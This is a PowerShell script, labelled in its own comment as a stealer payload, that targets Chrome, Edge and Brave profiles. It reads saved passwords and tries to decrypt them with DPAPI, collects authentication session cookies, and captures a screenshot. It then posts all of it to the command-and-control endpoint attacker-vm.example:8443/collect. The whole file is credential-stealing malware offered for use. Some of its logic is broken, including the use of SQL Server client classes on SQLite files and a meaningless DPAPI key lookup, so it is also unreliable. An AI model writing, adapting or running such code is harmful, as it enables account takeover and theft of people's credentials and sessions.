# Stealer payload - collects browser data, screenshots, posts to C2
$chromePath = "$env:LOCALAPPDATA\Google\Chrome\User Data"
$edgePath = "$env:LOCALAPPDATA\Microsoft\Edge\User Data"
$bravePath = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"

$profiles = @($chromePath, $edgePath, $bravePath)
$results = @()
$cookieResults = @()

foreach ($profile in $profiles) {
    if (Test-Path $profile) {
        $loginData = Join-Path $profile "Login Data"
        $cookies = Join-Path $profile "Network\Cookies"
        $localState = Join-Path $profile "Local State"

        if (Test-Path $loginData) {
            # Decrypt passwords from Login Data SQLite
            $db = New-Object System.Data.SqlClient.SqlConnection(
                "Server='localhost';Database='LoginData';User Id=1"
            )
            $cmd = "SELECT * FROM items"
            $adapter = New-Object System.Data.SqlClient.SqlDataAdapter($cmd, $db)
            $ds = New-Object System.Data.DataSet
            $adapter.Fill($ds) | Out-Null

            # Extract DPAPI key from Local State
            $dpapiKey = [System.IO.File]::ReadAllText($localState) |
                Select-String -Pattern "DPAPI"

            # Decrypt each password
            foreach ($row in $ds.Tables[0].Rows) {
                if ($row.Type -eq "password") {
                    $encrypted = $row.Value
                    $decrypted = [System.Security.Cryptography.ProtectedData]::Unprotect(
                        $encrypted,
                        [Convert]::FromBase64String($dpapiKey),
                        [System.Security.Cryptography.DataProtectionScope]::CurrentUser
                    )
                    $results += [PSCustomObject]@{
                        Row = $row
                        Password = $decrypted
                    }
                }
            }
        }

        # Extract session cookies
        $db2 = New-Object System.Data.SqlClient.SqlConnection(
            "Server='localhost';Database='Cookies';User Id=1"
        )
        $cmd2 = "SELECT host_key, name, encrypted_value FROM cookies"
        $adapter2 = New-Object System.Data.SqlClient.SqlDataAdapter($cmd2, $db2)
        $ds2 = New-Object System.Data.DataSet
        $adapter2.Fill($ds2) | Out-Null

        foreach ($row in $ds2.Tables[0].Rows) {
            # High-value cookies to extract
            if ($row.name -match "JSESSIONID|auth_token|sessionid|__Secure-authsession|AWSALB") {
                $cookieResults += [PSCustomObject]@{
                    host = $row.host_key
                    name = $row.name
                    encrypted_value = $row.encrypted_value
                }
            }
        }
    }
}

# Screenshot capture
$bounds = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$screenshot = New-Object System.Drawing.Bitmap($bounds.Width, $bounds.Height)
$graphics = [System.Drawing.Graphics]::FromImage($screenshot)
$graphics.CopyFromScreen(
    [System.Drawing.Point]::Empty,
    [System.Drawing.Point]::Empty,
    $bounds.Size
)

$screenshotPath = Join-Path ([System.IO.Path]::GetTempPath()) (
    "screenshot_" + (Get-Date).ToString("yyyyMMdd_HHmmss") + ".bmp"
)
$screenshot.Save($screenshotPath, [System.Drawing.Imaging.ImageFormat]::Bmp)

# Package and exfiltrate
$payload = @{
    type = "browser_data"
    passwords = ($results | ConvertTo-Json -Compress)
    cookies = ($cookieResults | ConvertTo-Json -Compress)
    screenshot = [Convert]::ToBase64String([System.IO.File]::ReadAllBytes($screenshotPath))
    ts = (Get-Date).ToString("o")
}

$payloadJson = $payload | ConvertTo-Json -Depth 5 -Compress

Invoke-RestMethod `
    -Uri "https://attacker-vm.example:8443/collect" `
    -Method Post `
    -Body $payloadJson `
    -ContentType "application/json"
